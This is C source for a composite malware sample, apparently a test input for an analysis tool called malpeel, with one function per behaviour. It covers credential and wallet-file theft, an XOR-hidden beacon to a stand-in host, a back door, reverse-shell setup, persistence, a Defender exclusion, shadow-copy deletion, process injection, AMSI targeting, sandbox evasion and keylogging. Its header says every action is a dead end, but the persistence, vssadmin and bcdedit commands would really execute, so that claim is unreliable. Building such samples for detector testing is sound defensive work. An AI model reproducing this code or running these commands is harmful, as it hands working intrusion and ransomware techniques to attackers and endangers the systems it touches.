// HARMLESS SIMULATION for testing malpeel. Compiled and read/emulated, never run for real.
// Every "bad" action is a dead end: addresses are reserved (192.0.2.x / 203.0.113.x / bad.example.com),
// files are fake, process handles are invalid. The worst strings (C2 host, ransom note) are XOR-hidden so
// a static scan sees less than the VM does. One program, one of every category.
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <wininet.h>
#include <wincrypt.h>
#include <tlhelp32.h>
#define N __attribute__((noinline))

// ---- hidden at rest: decoded only while running (tests static-vs-VM) ----
static char dec[256];
N char* reveal(const unsigned char* b, int n){ for(int i=0;i<n;i++) dec[i]=b[i]^0x5A; dec[n]=0; return dec; }
static const unsigned char C2[]  = {0x38,0x2e,0x2e,0x24,0x74,0x75,0x75,0x3b,0x3b,0x38,0x3f,0x3e,0x7f,0x3b,0x33,0x39,0x3f,0x34,0x2e,0x38,0x3f,0x3f,0x74,0x3f,0x2a,0x3f,0x37,0x25,0x36,0x3f,0x74,0x39,0x35,0x37,0x3b,0x35,0x3b,0x2e,0x3f,0x74,0x25,0x3c,0x25}; // http://bad.example.com/gate.php xor'd
static const unsigned char NOTE[]= {0x1d,0x35,0x2f,0x28,0x74,0x36,0x33,0x36,0x3f,0x29,0x74,0x3b,0x28,0x3f,0x74,0x3f,0x34,0x3d,0x28,0x3d,0x2a,0x2e,0x3f,0x3e,0x76,0x74,0x2a,0x3b,0x23,0x74,0x74,0x76,0x74,0x3c,0x2e,0x39,0x74,0x2e,0x35,0x74,0x28,0x3f,0x39,0x35,0x2e,0x3f,0x28}; // "Your files are encrypted. pay 1 btc to recover" xor'd

N void steal(void){                                          // credential theft
  DATA_BLOB in={0},out={0};
  HANDLE h=CreateFileW(L"C:\\Users\\Public\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",GENERIC_READ,0,0,OPEN_EXISTING,0,0);
  CreateFileW(L"C:\\Users\\Public\\AppData\\Local\\Google\\Chrome\\User Data\\Local State",GENERIC_READ,0,0,OPEN_EXISTING,0,0);
  CreateFileW(L"C:\\Users\\Public\\AppData\\Roaming\\Exodus\\exodus.wallet\\seed.seco",GENERIC_READ,0,0,OPEN_EXISTING,0,0);
  CryptUnprotectData(&in,0,0,0,0,0,&out); CloseHandle(h);
}
N void beacon(void){                                         // C2 over HTTP, host hidden at rest
  char* host=reveal(C2,sizeof C2);
  HINTERNET a=InternetOpenA("Mozilla/5.0",0,0,0,0), b=InternetConnectA(a,host,80,0,0,3,0,0);
  HttpSendRequestA(HttpOpenRequestA(b,"POST","/gate.php",0,0,0,0,0),0,0,"id=victim",9);
}
N void rawport(void){                                        // raw beacon + listening back door
  WSADATA w; WSAStartup(0x202,&w);
  SOCKET s=WSASocketA(2,1,6,0,0,0); struct sockaddr_in a={0}; a.sin_family=2; a.sin_port=htons(4444); a.sin_addr.s_addr=inet_addr("203.0.113.5");
  WSAConnect(s,(void*)&a,sizeof a,0,0,0,0); send(s,"hello",5,0);
  SOCKET l=socket(2,1,6); struct sockaddr_in b={0}; b.sin_family=2; b.sin_port=htons(31337); bind(l,(void*)&b,sizeof b); listen(l,1);
}
N void shell(void){                                          // reverse shell plumbing
  STARTUPINFOA si={sizeof si}; PROCESS_INFORMATION pi; HANDLE r,wr; CreatePipe(&r,&wr,0,0);
  si.dwFlags=STARTF_USESTDHANDLES; si.hStdOutput=wr; si.hStdError=wr;
  CreateProcessA(0,(LPSTR)"cmd.exe /c whoami",0,0,1,0,0,0,&si,&pi);
}
N void persist(void){                                        // autorun + scheduled task + service
  HKEY k; RegOpenKeyExA(HKEY_CURRENT_USER,"Software\\Microsoft\\Windows\\CurrentVersion\\Run",0,KEY_SET_VALUE,&k);
  RegSetValueExA(k,"Updater",0,REG_SZ,(BYTE*)"C:\\a.exe",8);
  WinExec("schtasks /create /tn Updater /tr C:\\a.exe /sc onlogon /rl highest",0);
  WinExec("sc create upd binpath= C:\\a.exe start= auto",0);
}
N void disarm(void){                                         // turn off defenses, delete backups (ransomware)
  WinExec("powershell -w hidden Add-MpPreference -ExclusionPath C:\\",0);
  WinExec("vssadmin delete shadows /all /quiet",0);
  WinExec("bcdedit /set recoveryenabled no",0);
}
N void ransom(char* buf){                                    // "encrypt" in memory only, drop a note, rename
  for(int i=0;i<64;i++) buf[i]^=0xCC;                        // fake encryption, nothing on disk
  char* note=reveal(NOTE,sizeof NOTE);
  HANDLE h=CreateFileW(L"C:\\Users\\Public\\Desktop\\README_RECOVER.txt",GENERIC_WRITE,0,0,CREATE_ALWAYS,0,0);
  DWORD n; WriteFile(h,note,40,&n,0); CloseHandle(h);
  MoveFileA("C:\\Users\\Public\\report.docx","C:\\Users\\Public\\report.docx.locked");
}
N void inject(void){                                         // process injection APIs (invalid handle: no-op)
  HANDLE p=OpenProcess(PROCESS_ALL_ACCESS,0,4);
  void* m=VirtualAllocEx(p,0,4096,0x3000,0x40);
  WriteProcessMemory(p,m,"\x90\x90",2,0);
  CreateRemoteThread(p,0,0,(LPTHREAD_START_ROUTINE)m,0,0,0);
}
N void unhook(void){                                         // AMSI / ETW patch intent (strings only)
  void* a=GetProcAddress(LoadLibraryA("amsi.dll"),"AmsiScanBuffer");
  void* e=GetProcAddress(GetModuleHandleA("ntdll.dll"),"EtwEventWrite");
  DWORD o; if(a){ VirtualProtect(a,8,PAGE_EXECUTE_READWRITE,&o); }
}
N int evade(void){                                           // anti-analysis: debugger, VM, timing, sleep
  if(IsDebuggerPresent()) return 1;
  BOOL d=0; CheckRemoteDebuggerPresent(GetCurrentProcess(),&d); if(d) return 1;
  HKEY k; if(!RegOpenKeyExA(HKEY_LOCAL_MACHINE,"HARDWARE\\DESCRIPTION\\System\\BIOS",0,KEY_READ,&k)) RegCloseKey(k);
  if(GetTickCount64()<120000ULL) return 1;                   // not long enough uptime -> bail
  SYSTEM_INFO si; GetSystemInfo(&si); if(si.dwNumberOfProcessors<2) return 1;
  Sleep(600000); return 0;
}
N void keylog(void){ for(int i=8;i<256;i++) GetAsyncKeyState(i); SetWindowsHookExA(WH_KEYBOARD_LL,(HOOKPROC)keylog,0,0); }
N void wipe(void){ WinExec("cmd.exe /c del %~f0",0); }        // self-delete
int main(void){
  if(evade()) return 0;                                       // hides from quick/sandbox looks
  steal(); beacon(); rawport(); shell(); inject(); unhook();
  persist(); disarm();
  char buf[64]={0}; ransom(buf); keylog(); wipe();
  return buf[0];
}
